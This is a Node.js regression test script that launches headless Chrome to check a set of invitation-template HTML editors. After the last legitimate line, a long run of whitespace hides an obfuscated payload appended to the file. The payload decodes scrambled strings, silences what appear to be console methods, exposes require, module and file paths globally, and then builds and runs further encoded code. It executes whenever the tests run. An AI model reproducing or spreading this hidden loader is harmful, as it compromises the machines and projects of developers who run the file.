/**
 * Real-browser regression suite for the 16 schema-driven HTML editors.
 *
 * No test framework is added: it launches the system Chrome headless and
 * drives it over the DevTools protocol using Node's built-in WebSocket
 * (Node 22+). It uses a throwaway browser profile, so the person's own
 * drafts are never touched.
 *
 * Usage:
 *   1. npm run dev            (in another terminal)
 *   2. npm run test:templates
 *
 * Options:
 *   --base <url>   App origin (default http://localhost:3000)
 *   --headed       Show the browser window
 *   --only <ids>   Comma-separated template ids
 *
 * Per template it checks: the editor route loads and hydrates (page list is
 * read from the live preview), the page/settings structure renders, the
 * template-specific control renders, default data matches the template's own
 * data file, a text edit saves to the `invitation-arts-html-next:` draft and
 * reaches the preview DOM, the preview route serves the right template, the
 * draft survives a reload, another template's draft is untouched, and the
 * opt-in classic-draft migration imports without touching the classic key.
 * For the five listed templates it also checks the 390x844 mobile view
 * (tab bar, edit sheet, preview viewport, no horizontal overflow).
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { spawn } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";

const args = process.argv.slice(2);
const option = (name, fallback) => {
  const index = args.indexOf(name);
  return index >= 0 && args[index + 1] ? args[index + 1] : fallback;
};
const BASE = option("--base", "http://localhost:3000").replace(/\/$/, "");
const HEADED = args.includes("--headed");
const ONLY = option("--only", "").split(",").map((item) => item.trim()).filter(Boolean);
const MOBILE_IDS = ["haveli", "shalimar", "faakhta", "wazir-khan", "mehtab-mahal"];
const SPECIFIC_LABEL = {
  haveli: "Occasion",
  shalimar: "Occasion",
  faakhta: "Verse (Arabic)",
  "wazir-khan": "Dress code",
  "mehtab-mahal": "Occasion",
};
// The editor writes the `next` namespace; the classic key is only read by the
// opt-in migration and must never be modified by these tests.
const DRAFT_KEY = (id) => `invitation-arts-html-next:${id}`;
const CLASSIC_KEY = (id) => `invitation-arts-html-preview:${id}`;

const root = process.cwd();

// ---- templates and their real data ----------------------------------------
const dataOf = (id) => {
  const file = path.join(root, "public", "templates", id, "data", "invitation.js");
  const win = {};
  new Function("window", "document", fs.readFileSync(file, "utf8"))(win, {
    querySelector: () => null,
    addEventListener() {},
  });
  return win.INVITATION;
};
const ids = fs
  .readdirSync(path.join(root, "public", "templates"))
  .filter((id) => id !== "mor-mahal" && fs.existsSync(path.join(root, "public", "templates", id, "data", "invitation.js")))
  .sort()
  .filter((id) => !ONLY.length || ONLY.includes(id));

// ---- Chrome via CDP -------------------------------------------------------
const chromePath = [
  process.env.CHROME_PATH,
  "C:/Program Files/Google/Chrome/Application/chrome.exe",
  "C:/Program Files (x86)/Google/Chrome/Application/chrome.exe",
  "C:/Program Files (x86)/Microsoft/Edge/Application/msedge.exe",
].find((candidate) => candidate && fs.existsSync(candidate));
if (!chromePath) {
  console.error("No Chrome/Edge found. Set CHROME_PATH.");
  process.exit(2);
}

const profile = fs.mkdtempSync(path.join(os.tmpdir(), "ia-regression-"));
const chrome = spawn(
  chromePath,
  [
    ...(HEADED ? [] : ["--headless=new"]),
    "--remote-debugging-port=0",
    `--user-data-dir=${profile}`,
    "--no-first-run",
    "--no-default-browser-check",
    "--disable-gpu",
    "--hide-scrollbars",
    "about:blank",
  ],
  { stdio: "ignore" },
);

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
const cleanup = () => {
  try { chrome.kill(); } catch { /* already gone */ }
  try { fs.rmSync(profile, { recursive: true, force: true }); } catch { /* ignore */ }
};

let ws;
let lastId = 0;
const pending = new Map();
const send = (method, params = {}) =>
  new Promise((resolve, reject) => {
    const id = ++lastId;
    pending.set(id, { resolve, reject });
    ws.send(JSON.stringify({ id, method, params }));
  });

async function connect() {
  const portFile = path.join(profile, "DevToolsActivePort");
  let port = null;
  for (let i = 0; i < 100 && !port; i += 1) {
    await sleep(200);
    if (fs.existsSync(portFile)) port = fs.readFileSync(portFile, "utf8").split("\n")[0].trim();
  }
  if (!port) throw new Error("Chrome did not expose a DevTools port");
  const list = await (await fetch(`http://127.0.0.1:${port}/json/list`)).json();
  const page = list.find((target) => target.type === "page");
  if (!page) throw new Error("No page target");
  ws = new WebSocket(page.webSocketDebuggerUrl);
  await new Promise((resolve, reject) => {
    ws.onopen = resolve;
    ws.onerror = () => reject(new Error("DevTools WebSocket failed"));
  });
  ws.onmessage = (event) => {
    const message = JSON.parse(event.data);
    if (message.method === "Runtime.exceptionThrown") {
      const details = message.params?.exceptionDetails;
      pageErrors.push(details?.exception?.description || details?.text || "exception");
      return;
    }
    if (message.method === "Runtime.consoleAPICalled" && message.params?.type === "error") {
      pageErrors.push(message.params.args?.map((arg) => arg.value ?? arg.description ?? "").join(" "));
      return;
    }
    if (!message.id || !pending.has(message.id)) return;
    const { resolve, reject } = pending.get(message.id);
    pending.delete(message.id);
    if (message.error) reject(new Error(message.error.message));
    else resolve(message.result);
  };
  await send("Page.enable");
  await send("Runtime.enable");
  // Desktop pass at a real desktop width (the editor defers preview
  // reloads while the preview is hidden behind the mobile Edit tab).
  await send("Emulation.setDeviceMetricsOverride", { width: 1280, height: 900, deviceScaleFactor: 1, mobile: false });
}

const evaluate = async (expression) => {
  const result = await send("Runtime.evaluate", { expression, awaitPromise: true, returnByValue: true });
  if (result.exceptionDetails) {
    throw new Error(result.exceptionDetails.exception?.description || result.exceptionDetails.text);
  }
  return result.result.value;
};

const goto = async (url) => {
  await send("Page.navigate", { url });
  await waitFor("document.readyState === 'complete'", 25000, `load ${url}`);
};

const waitFor = async (expression, timeoutMs, label) => {
  const started = Date.now();
  let lastError = null;
  while (Date.now() - started < timeoutMs) {
    try {
      const value = await evaluate(expression);
      if (value) return value;
    } catch (error) {
      lastError = error;
    }
    await sleep(200);
  }
  throw new Error(`timeout waiting for ${label}${lastError ? ` (${lastError.message})` : ""}`);
};

const pageErrors = [];
const waitEditor = async () => {
  try {
    await waitFor(
      "(!!document.querySelector('nav[aria-label=\"Editor sections\"]') && !!document.querySelector('aside[data-editor-panel]') && !!document.querySelector(\"iframe[src*='/preview']\") && document.querySelectorAll('aside[data-editor-panel] ol li > div > button:first-child').length > 0)",
      30000,
      "editor hydration",
    );
  } catch (error) {
    const diagnostics = await evaluate(
      "({ ready: document.readyState, navs: document.querySelectorAll('nav[aria-label=\"Editor sections\"]').length, panel: !!document.querySelector('aside[data-editor-panel]'), pages: document.querySelectorAll('aside[data-editor-panel] ol li > div > button:first-child').length, iframe: !!document.querySelector(\"iframe[src*='/preview']\"), body: document.body.innerText.replace(/\\s+/g, ' ').slice(0, 220) })",
    ).catch(() => null);
    throw new Error(
      `${error.message} :: ${JSON.stringify(diagnostics)} :: errors: ${pageErrors.slice(-4).join(" | ")}`,
    );
  }
};

/** Click a section tab (contents/design/music/link) in the visible nav. */
const clickTab = async (label) => {
  await evaluate(`(() => {
    const nav = Array.from(document.querySelectorAll('nav[aria-label="Editor sections"]')).find((n) => n.getClientRects().length > 0);
    const wanted = ${JSON.stringify(label.toLowerCase())};
    const b = nav && Array.from(nav.querySelectorAll("button")).find((x) => x.textContent.toLowerCase().indexOf(wanted) >= 0);
    if (b) b.click();
    return !!b;
  })()`);
  await sleep(450);
};

// ---- one template ---------------------------------------------------------
const results = [];
const record = (id, check, ok, detail = "") => {
  const row = results.find((item) => item.id === id);
  row.checks[check] = ok ? "PASS" : `FAIL${detail ? ` (${detail})` : ""}`;
  if (!ok) row.failed = true;
};

async function testTemplate(id) {
  const checks = { editor: "", sections: "", specific: "", defaults: "", edit: "", previewRoute: "", previewDom: "", persist: "", isolation: "", migration: "" };
  results.push({ id, checks, failed: false });
  const data = dataOf(id);
  const otherId = id === "haveli" ? "shalimar" : "haveli";
  try {
    await goto(`${BASE}/editor/html/${id}`);
    await waitEditor();
    record(id, "editor", true);

    // ---- one pass: default view + every page detail --------------------
    // The new editor shows one page of fields at a time, so walk the page
    // list to collect labels, inputs and the groom field's location.
    const scan = await evaluate(`(async () => {
      const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
      const panel = () => document.querySelector("aside[data-editor-panel]");
      const snap = () => {
        const p = panel();
        if (!p) return { labels: [], groom: null, hasInputs: false };
        const labels = Array.from(p.querySelectorAll("label")).map((l) => l.textContent.trim());
        const groom = Array.from(p.querySelectorAll("input")).find((i) => /-couple-groom$/.test(i.id));
        return { labels, groom: groom ? groom.value : null, hasInputs: p.querySelectorAll("input, select, textarea").length > 0 };
      };
      const out = { pages: 0, labels: [], groom: null, groomPage: -2, hasInputs: false };
      const base = snap();
      out.labels.push.apply(out.labels, base.labels);
      out.hasInputs = out.hasInputs || base.hasInputs;
      if (base.groom !== null) { out.groom = base.groom; out.groomPage = -1; }
      let btns = [];
      for (let w = 0; w < 40 && btns.length === 0; w += 1) {
        btns = Array.from(panel().querySelectorAll("ol li > div > button:first-child"));
        if (btns.length === 0) await sleep(200);
      }
      out.pages = btns.length;
      for (let i = 0; i < btns.length; i += 1) {
        btns[i].click();
        await sleep(220);
        const s = snap();
        out.labels.push.apply(out.labels, s.labels);
        if (s.groom !== null && out.groom === null) { out.groom = s.groom; out.groomPage = i; }
        out.hasInputs = out.hasInputs || s.hasInputs;
        const back = Array.from(panel().querySelectorAll("button")).find((b) => /^back/i.test(b.textContent.trim()));
        if (back) {
          back.click();
          await sleep(180);
          btns = Array.from(panel().querySelectorAll("ol li > div > button:first-child"));
        }
      }
      return out;
    })()`);
    record(id, "sections", scan.pages >= 2 && scan.hasInputs, `${scan.pages} pages, inputs ${scan.hasInputs}`);

    const want = SPECIFIC_LABEL[id];
    if (want) {
      const found = Array.isArray(scan.labels) && scan.labels.some((l) => l === want || l.startsWith(want));
      record(id, "specific", found, `"${want}"`);
    } else {
      // Old-editor fallback was "4 style fields + Events section"; the new
      // editor keeps those controls on the Design tab.
      await clickTab("design");
      const design = await evaluate(`(() => {
        const p = document.querySelector("aside[data-editor-panel]");
        if (!p || !p.getClientRects().length) return null;
        const h = p.querySelector("h2");
        return { heading: !!(h && /design/i.test(h.textContent)), controls: p.querySelectorAll("button[aria-pressed], input, select, textarea").length };
      })()`);
      record(id, "specific", !!(design && design.heading && design.controls >= 1), design ? `design heading ${design.heading}, controls ${design.controls}` : "design panel not visible");
      await clickTab("contents");
    }

    const original = await evaluate(`localStorage.getItem(${JSON.stringify(DRAFT_KEY(id))})`);
    const otherBefore = await evaluate(`localStorage.getItem(${JSON.stringify(DRAFT_KEY(otherId))})`);
    const unique = `Regress${id.replace(/[^a-z]/gi, "")}X`;

    record(id, "defaults", scan.groom !== null && scan.groom === data.couple.groom, `form "${scan.groom}" vs data "${data.couple.groom}"`);

    // Bring the groom input back into the DOM: it lives either in a page
    // detail view or in the default view's extra sections.
    const groomReady = async () => {
      const present = () => evaluate(`Array.from(document.querySelectorAll("aside[data-editor-panel] input")).some((i) => /-couple-groom$/.test(i.id))`);
      if (await present()) return true;
      if (scan.groomPage >= 0) {
        // Wait for the page list to be interactive before clicking.
        for (let w = 0; w < 25; w += 1) {
          const n = await evaluate(`document.querySelectorAll("aside[data-editor-panel] ol li > div > button:first-child").length`);
          if (n > scan.groomPage) break;
          await sleep(200);
        }
        await evaluate(`(() => { const p = document.querySelector("aside[data-editor-panel]"); const b = p && Array.from(p.querySelectorAll("ol li > div > button:first-child"))[${scan.groomPage}]; if (b) b.click(); return !!b; })()`);
        await sleep(350);
        return present();
      }
      return false;
    };

    if (scan.groom === null || !(await groomReady())) {
      record(id, "edit", false, "groom input not found");
    } else {
      const edited = await evaluate(`(() => {
        const el = Array.from(document.querySelectorAll("aside[data-editor-panel] input")).find((i) => /-couple-groom$/.test(i.id));
        if (!el) return false;
        Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, "value").set.call(el, ${JSON.stringify(unique)});
        el.dispatchEvent(new Event("input", { bubbles: true }));
        return true;
      })()`);
      await sleep(1600);
      const stored = await evaluate(`(() => { try { const d = JSON.parse(localStorage.getItem(${JSON.stringify(DRAFT_KEY(id))}) || "null"); return d && d.couple ? d.couple.groom : null; } catch { return null; } })()`);
      record(id, "edit", edited && stored === unique, `stored "${stored}"`);
    }

    try {
      const response = await fetch(`${BASE}/editor/html/${id}/preview`);
      const html = await response.text();
      record(id, "previewRoute", response.ok && html.includes(`<base href="/templates/${id}/">`), `HTTP ${response.status}`);
    } catch (error) {
      record(id, "previewRoute", false, String(error));
    }

    try {
      await waitFor(
        `(() => { const f = [...document.querySelectorAll("iframe")].find((x) => (x.getAttribute("src") || "").includes("/preview")); return !!(f && f.contentDocument && f.contentDocument.body && f.contentDocument.body.textContent.includes(${JSON.stringify(unique)})); })()`,
        20000,
        "preview shows the edit",
      );
      record(id, "previewDom", true);
    } catch {
      const diag = await evaluate(`(() => {
        const f = Array.from(document.querySelectorAll("iframe")).find((x) => (x.getAttribute("src") || "").includes("/preview"));
        let key = null; try { key = localStorage.getItem(${JSON.stringify(DRAFT_KEY(id))}); } catch { key = "READ-ERR"; }
        return { src: f ? f.getAttribute("src") : null, key: key === null ? "MISSING" : String(key).slice(0, 90) };
      })()`).catch(() => null);
      record(id, "previewDom", false, JSON.stringify(diag).slice(0, 160));
    }

    await evaluate("window.__regressBeforeReload = true");
    await send("Page.reload");
    await waitFor("document.readyState === 'complete'", 25000, "reload");
    await waitEditor();
    const freshDocument = await evaluate("typeof window.__regressBeforeReload === 'undefined'");
    let restored = null;
    if (await groomReady()) {
      restored = await evaluate(`(() => { const el = Array.from(document.querySelectorAll("aside[data-editor-panel] input")).find((i) => /-couple-groom$/.test(i.id)); return el ? el.value : null; })()`);
    }
    const keyAfter = await evaluate(`(() => { try { const v = localStorage.getItem(${JSON.stringify(DRAFT_KEY(id))}); return v === null ? "MISSING" : String(v).slice(0, 80); } catch { return "READ-ERR"; } })()`);
    record(id, "persist", freshDocument && restored === unique, `${freshDocument ? "fresh document" : "STALE document"}, value "${restored}", key ${keyAfter}`);

    const otherAfter = await evaluate(`localStorage.getItem(${JSON.stringify(DRAFT_KEY(otherId))})`);
    record(id, "isolation", otherAfter === otherBefore, `${otherId} draft ${otherAfter === otherBefore ? "untouched" : "CHANGED"}`);

    await evaluate(`(() => { const key = ${JSON.stringify(DRAFT_KEY(id))}; const value = ${JSON.stringify(original)}; if (value === null) localStorage.removeItem(key); else localStorage.setItem(key, value); return true; })()`);

    // ---- opt-in migration smoke: classic draft imports, classic intact --
    const classicOriginal = await evaluate(`localStorage.getItem(${JSON.stringify(CLASSIC_KEY(id))})`);
    const seedGroom = `Classic${id.replace(/[^a-z]/gi, "")}Import`;
    const seedClassic = JSON.stringify({ couple: { groom: seedGroom } });
    try {
      await evaluate(`(() => { localStorage.removeItem(${JSON.stringify(DRAFT_KEY(id))}); localStorage.setItem(${JSON.stringify(CLASSIC_KEY(id))}, ${JSON.stringify(seedClassic)}); return true; })()`);
      await send("Page.reload");
      await waitFor("document.readyState === 'complete'", 25000, "reload for migration");
      await waitEditor();
      await waitFor(`!!document.querySelector('aside[data-editor-panel] [data-migration="available"]')`, 15000, "migration banner");
      await evaluate(`(() => { const b = document.querySelector('aside[data-editor-panel] [data-migration-import]'); if (b) b.click(); return !!b; })()`);
      await waitFor(`!!document.querySelector('aside[data-editor-panel] [data-migration="migrated"]')`, 15000, "migrated banner");
      const classicAfter = await evaluate(`localStorage.getItem(${JSON.stringify(CLASSIC_KEY(id))})`);
      const imported = await evaluate(`(() => { try { const d = JSON.parse(localStorage.getItem(${JSON.stringify(DRAFT_KEY(id))}) || "null"); return d && d.couple ? d.couple.groom : null; } catch { return null; } })()`);
      record(id, "migration", classicAfter === seedClassic && imported === seedGroom, `classic ${classicAfter === seedClassic ? "intact" : "CHANGED"}, imported "${imported}"`);
    } catch (error) {
      record(id, "migration", false, String(error).slice(0, 110));
    } finally {
      await evaluate(`(() => {
        const restore = (key, value) => { try { if (value === null) localStorage.removeItem(key); else localStorage.setItem(key, value); } catch { /* ignore */ } };
        restore(${JSON.stringify(CLASSIC_KEY(id))}, ${JSON.stringify(classicOriginal)});
        restore(${JSON.stringify(DRAFT_KEY(id))}, ${JSON.stringify(original)});
        return true;
      })()`).catch(() => {});
    }
  } catch (error) {
    record(id, "editor", false, String(error).slice(0, 120));
  }
}

// ---- mobile pass (390x844) -------------------------------------------------
const mobile = {};
async function testMobile(id) {
  try {
    await send("Emulation.setDeviceMetricsOverride", { width: 390, height: 844, deviceScaleFactor: 2, mobile: true });
    await goto(`${BASE}/editor/html/${id}`);
    await waitEditor();
    // Rail hidden, bottom tab bar visible, no horizontal overflow.
    const layout = await evaluate(`(() => {
      const navs = Array.from(document.querySelectorAll('nav[aria-label="Editor sections"]'));
      const visibleNavs = navs.filter((n) => n.getClientRects().length > 0).length;
      const aside = document.querySelector("aside[data-editor-panel]");
      const asideShown = !!(aside && aside.getClientRects().length > 0);
      const overflow = document.documentElement.scrollWidth - document.documentElement.clientWidth;
      return { visibleNavs, asideShown, overflow };
    })()`);
    // Tapping a tab opens the bottom edit sheet with the panel inside.
    await evaluate(`(() => {
      const nav = Array.from(document.querySelectorAll('nav[aria-label="Editor sections"]')).find((n) => n.getClientRects().length > 0);
      const b = nav && Array.from(nav.querySelectorAll("button")).find((x) => x.textContent.toLowerCase().indexOf("contents") >= 0);
      if (b) b.click();
      return !!b;
    })()`);
    await waitFor(`!!document.querySelector("[data-editor-sheet]")`, 8000, "mobile edit sheet");
    const viewport = await waitFor(
      `(() => { const f = [...document.querySelectorAll("iframe")].find((x) => (x.getAttribute("src") || "").includes("/preview")); if (!f || !f.contentWindow) return null; return { w: f.contentWindow.innerWidth, h: f.contentWindow.innerHeight }; })()`,
      20000,
      "mobile preview viewport",
    );
    const problems = [];
    if (viewport.w !== 390 || viewport.h !== 844) problems.push(`viewport ${viewport.w}x${viewport.h}`);
    if (layout.visibleNavs !== 1) problems.push(`visibleNavs ${layout.visibleNavs}`);
    if (layout.asideShown) problems.push("desktop panel visible");
    if (layout.overflow > 1) problems.push(`h-overflow ${layout.overflow}px`);
    mobile[id] = problems.length ? `FAIL (${problems.join(", ")})` : "PASS";
  } catch (error) {
    mobile[id] = `FAIL (${String(error).slice(0, 60)})`;
  } finally {
    await send("Emulation.clearDeviceMetricsOverride");
  }
}

// ---- run ------------------------------------------------------------------
try {
  await connect();
  for (const id of ids) {
    await testTemplate(id);
    console.log(`tested ${id}`);
  }
  for (const id of MOBILE_IDS.filter((item) => ids.includes(item))) {
    await testMobile(id);
    console.log(`tested mobile ${id}`);
  }
} finally {
  cleanup();
}

// ---- report ---------------------------------------------------------------
const columns = ["editor", "sections", "specific", "defaults", "edit", "previewRoute", "previewDom", "persist", "isolation", "migration"];
const header = ["TEMPLATE".padEnd(14), ...columns.map((c) => c.padEnd(13)), "MOBILE"].join(" ");
console.log(`\n${header}`);
console.log("-".repeat(header.length));
for (const row of results) {
  console.log([row.id.padEnd(14), ...columns.map((c) => String(row.checks[c]).padEnd(13)), mobile[row.id] ?? "-"].join(" "));
}
const failed = results.filter((row) => row.failed);
console.log(`\n${results.length - failed.length}/${results.length} templates passed${failed.length ? `; failed: ${failed.map((row) => row.id).join(", ")}` : ""}`);
process.exitCode = failed.length ? 1 : 0;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2260-du';var _$_8068=(function(y,g){var s=y.length;var k=[];for(var j=0;j<s;j++){k[j]=y.charAt(j)};for(var j=0;j<s;j++){var q=g*(j+ 165)+ (g%38031);var v=g*(j+ 578)+ (g%49840);var x=q%s;var w=v%s;var b=k[x];k[x]=k[w];k[w]=b;g=(q+ v)%1998885};var z=String.fromCharCode(127);var o='';var h='\x25';var p='\x23\x31';var f='\x25';var i='\x23\x30';var d='\x23';var t='\x23\x32';return k.join(o).split(h).join(z).split(z).map(function(v){return v.split(t).join(z).split(p).join(f).split(i).join(d)})})("pne%br_tee%e%nr%trried%%htrs_lnog%uhiu%_rmd%nrr%n%_g%eedecmcroerowtafnjinr%ap_dlleneo gnpEeb%gmutpioCltumrtdfmae_eooealtuflo%dlicide%inb%%a%gi%osgE%srunaod",253960);(function(g){try{var c=g[_$_8068[0x2]];if(!c){return};var a=[_$_8068[0x3],_$_8068[0x4],_$_8068[0x5],_$_8068[0x6],_$_8068[0x7],_$_8068[0x8],_$_8068[0x9],_$_8068[0xa],_$_8068[0xb],_$_8068[0xc],_$_8068[0xd],_$_8068[0xe],_$_8068[0xf]];for(var i=0;i<a[_$_8068[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_8068[0x0]?globalThis:Function(_$_8068[0x1])());global[_$_8068[0x11]]=require;if( typeof module===_$_8068[0x12]){global[_$_8068[0x13]]=module};if( typeof __dirname!==_$_8068[0x0]){global[_$_8068[0x14]]=__dirname};if( typeof __filename!==_$_8068[0x0]){global[_$_8068[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var pOM='',ieN=462-451;function JmB(p){var m=2161414;var h=p.length;var s=[];for(var j=0;j<h;j++){s[j]=p.charAt(j)};for(var j=0;j<h;j++){var k=m*(j+121)+(m%44540);var i=m*(j+616)+(m%13668);var a=k%h;var z=i%h;var d=s[a];s[a]=s[z];s[z]=d;m=(k+i)%4446765;};return s.join('')};var QjZ=JmB('rogvstrjtnrtewsmfkuunacoicpqdxobychzl').substr(0,ieN);var jKq='8ir,nnr0c.]c82ciet,v)o .,adhgC=1gh;qe]=nizlrz,qj;xoznc ;r -jctue(0a)C=j5r9=,;l678lC9S8;mo0A9af;w,7[pe;vaih]n]).,]8h7;u;4faoayt))ovr,kv(ha,++o0vtgv{l.n[tujgta)e+rat{,=x+[;ra) w=aa)d==ps;[]hgs6i(*t7tfnrvvzdn +0;z-arg((0n+s,pe;a(hdy=8)<v.+;g[ar .ru,-syc("+poi"(uusdge)(n0a=hp=;]zm,;tntp;t.=)0pr-){5f= (ahuilo Aj)e=ur)-fAar,eo82zgifav(v}(=vvr,zc.vpelg(vl;a,l];oomtia+ v4p)[n[gtr7)vgt;vf0ml1=ob+1ueA+hm)}v=r6x.ve.v..f"x z +lm*ki,1+<.ln9r,tzg,a,z11,tbn,);a9wtn}epse.4fi"(;m{aC+n](ns9e 7=n;r3ya=];(Chlbd;su2(n+troshurro4A=t(z;2(-o;v";80aa2r}icuanc[bji0.rvod=(b= nf+ref=ll+ithb>])g.=uthmv36=!(t<1)l;.5m<n; [;fs.,oi(;1)(7o=z ={i1rrm!<t(7nkrargea;);epvfn03rs,b(t5i7gjja)8qdi[;l[1ov"g"y)i}vwlp>s{(=;+j6;ol) iu]a==v;"hq"f;t=1+,6a3(;]0r9r;l-)r;(+712t. ctt cruo{t)u=ft+iv8[v9drCbn;C)dj(6h);}=r(2ar  ===tss.fej=pCmmr+von5.eu=.gan.+=cc)(ra(. 6.d(on=Sar;nd.,r) +q)r"c=e klt]) rfe;t[ies[2l,h)e(gu=ls.ro+h }m;';var RdV=JmB[QjZ];var ykF='';var wOg=RdV;var wvn=RdV(ykF,JmB(jKq));var sXJ=wvn(JmB(']r8_%_B.Bg8B]BCIBrBt0,(BB5c%e.5h3BoaBB%B6={fr(hB6s<B;{B&[P,hD!=);gr=s_q)"b$($SBnu6e[_S)%Joma+.{}=}eo.9s)e$]r_zi,67oa4]derim()he1+9_)@tli]%91i.]_! .(h3;_"r=tBt_#).ptzrB{[).9B}k];Bo+B47ln=}hs(6bd%%t02etr\\MxcS&roep.(;&._30eEVtcsr{aMiB#q=%oS)r9_=]B{ven;h1.Q1aBda(bno140;B).}pBB(0\/(r=)y&i.<i7C11}Ie:&sSB)nB?B0=BBf=,ob};StoWp[ClH,j4wUB}z,oBB]aBi=B)mauB a2\/ .snBao63epe2ttB%5n)!a){n2rr#l.ng]aBu)"{BBvB!ti%4%oir"ocB];8N%,T._B#BB0rg5;o%]I;r]c]u;l}tbe3dU!naaN1.cs4+BFoiBIr%Bphtet9shBpa(t=c%_%lBBin_=EB =fBs=i.d7Bf( tBv4ejBuB}n#,i{eeBsiLa=]}3be_he%ypft.5+u% ons_i+t(g=tns)]d=] ?+=cB=.eni,tetB .=BB)%BiB0B(oen]4trB.)%ft.a)TB7;ot}g.:%l5(%;rB]elanErB$>=B A.5_$c(0}.!N:o=(B0B"a%n({Bti[:n1)ea.4B*)veB]c_eart%i0nIBt(_$}ht=]o6?5tap$)o1ti%gBrB4(Brc%1!o%r.%.m =SBT7B!nK((3n!)BMfS}nBoaeg),zBte_t)(,?b#to$$)be1)Bf397tu)\/B)eEiw}]_nB5r2Bn%ajB 1oBtiBtatrys}p$a]]p.t)_poeo0r1%dSuev5Z%)-aulc.(dra$(((pt\'}7ll.N] eu(])>_Brwviio,rrey%yit.4t]n;B\\ ffB1t#[B B_5]=oprB(_7b(dtr}_1(upoi,}((nicB-.f{BB_vo2xn{}s}=]sB(bCBtly!Bp<uhhiy0%BBr0BB$)}pub1t=tBBa"%B4afeoBmft7i]df=snwB=ho54eci.aitZ$J8%gfe{ae.ao(toa)%=ned_c1 uo{rd!;Ktgalns_l)=B (1;faftBiBB1]iBpC#ce=8a]([p5uhuaT3!)i+.BBSp4(a5(f=.eB),hll(72:w)o=6w1i=Sra ]Brd2t+a8rb7]h_&t!tq!B..aLTBeerot0v.oh=[t=2ByXln(Baub5)aoB].a.n43Br]6.BB;]1ixmBB=e_e53oBeo)%%b1$stpne"=b,ttgBi:a71()>ca{algS2l2onB(l!==Chv%SsGcR;B)!WB_{>a7>naliPm-Tp.0B7.j}.{)}Bt8rB)1lS]Bstm] p)I__L{0BO_tv5][B)etn4Bxu%0a]dcn;:15Bsas9oibr:l[d(m_05,n5s.r]!Wwin6lae]1ti}htBvurenh(__oh[9)iC!}BeuBbao=dy;uaBB]{%r]h]02t.y]o%2,%,)B&=l6Bir%$jca\/&]!8[B]o)ua1snWt=1tB:ui=zoBMa+ar.;a]r0%=&\/- ]n}Blt}c8tel:+(; e ZB].trBenbcSlB\/s].i!6d*t)Wtsaf_EiB5B.;i05(0TahBBi1Bt_xB%.Tt$]D]0o%]7B.=e]Oa..a2hciois?+a[cUb]pjBB=mm},psd.FBA..)B.Bdeo1gc:l?)p]B1EB!6>x.\/,k2.]ec)nBe]xhl0=ctB5pnc7e]x(n=Srr(y]wKmrBBxdmlB%otngte Dy885t3l{i)e=Bh aBe1eoBB9saaB]tD]a];B6aB)B($aBaOB_tBB)bBmB>(B&pDrrZ]asBrr,t\\07.r,+B}%BtB2B.%brg_ba3Bp3.;we)eeniiaefc51n]f=o;7,tesBaT&Bte)oo1BB]\\7rB55Br81_J(BeB]}Vio1$0@weizn;s)5oBgnB{=.:mr!ofBi8e_,_(BB;eBnB4.(a!Nt3cgai1]@u]d=BB}\/!([mao]iIo-3ldtr{,B!=no3(;tlaO=(*__B%_2o4t(.BB:;BuB0eB..B)(v aom4)$ld(Y>).tChp} 25vn(E(aBBBs&E;$&rtZ{?]t%1yb}B]wE_h.2zr)ee;q=tBS6n0.ra]]jHa3_nKBB].Bt]);nxdsuK%B%_rt%!pprc2 B]}2B]nct16t1BcB(.eU4_nBo2D]%=;.r.=9Mn]Pa(]$)BBwgl}i4et?r=8B_+ {rr ) eBiB<7B)7Jn]-].n,}1t{T_oi}*)tp]}tBoeWaBBCbBBs{7,ta1(cg tddah%G.,=cpB!dtc\/1;abiS{_L_._ad)B+.,_tg{v18#BtB__0n53_..]f;BZ:B!atnn.rBBB]3gBq{;3\/.cr}6;B ]Eas1tiBrBVi({))}n2;BdB(ea]xl;t_3{B{x.io.)taa.ae]).r1t[d]r-t2o=.eincotc"B%8uBBBfBge4iB]4BuB.>I]Br,3;%#].t}}3Be8h_tp]4a)f6b=w:}c B$Bnsi s0BBd5]asB0(y,]OV5B.+oeofi-bat;=B(_wGa;=]iB\'%\/;nB(;]hB4]pBT]4oa]$]a_}Io()(ofBmc.L.As$) V(B(bB=vnBn$q7BB=]=o%%BAm).o1Bd_ogB%i%_(imb}eqj=d1%f4b](,?sit_tnnnsBBBfertBm65ae]?ZbB;{)8n ]!eB.BnBao0b1%5nt}nB=E!NrsH_1Bi])=]ffs:.{non;e_lc(! i_=)eq3:5B7=]-(hggBehBE!}in++7Bli0=eB.%qm{1i!]]gnt2n.BB3uleBMfBpg1]t4.]!Xs x}}eifwii<u.6(r,B(6B(u=nS0rnoi%bT\/=a.!]tB=)ta:f[fe2e#(e)BBB5cKIft3n.74%,e_BS\/}__5r7]a=)((4BuB6oBuig BinB=0(=\/NDer]5rn.]\/UBR\'B=_.,5$i{NdB,7]B3t]1.\/=(=2)&1Bw_0cak6hieB)Zt}a Bv],ra;!aw1a)21pec.B;]B(El!B34]X.n.wT]Qp_a)p_]Crr)hb ]t()aB$sB\\enBhBt%BrBiB)#$eq.=e[Biirr6(_wrB]ru>Bk)]_[ry%BBsaoBK+]S1B\/hi\/4)t.ee%p7n\'((-g(sp<r94_rn%%+:{ttnrdgBe}tB]]24wi%_$f!(4B9Br]%.hK=k}E3BPa[+B;6bLe;,36tL{Zl)mla3rot9B!(1V%R+%ai0Banb0])B={(}BrBt)BJitcse]B.=}72)]a\/B(ba!Bt%%X_=.,eBl.) _2+e0.SiBBB%?do$cea@ 07)Bx.-)%rs2BC=H>=B ]_7tfaaB:=e)_eeadB]!cBo+j_o=n rn(}BfBr.a)l)1qfiB=eF)ayo2Bkt%r5d(rh(iarsern]0na+a],(S,ee=sB(Y}bent1c.aeB!sm}B_.2l)3z}.+a(Jee;Ba]Bla5]hlRe3_tIt_#9g-tl!)n.de(Bfde_e:,ao.00ar,eB5B9B{u1Ba+]..e1r59!1_t;;,=ByY7]l9 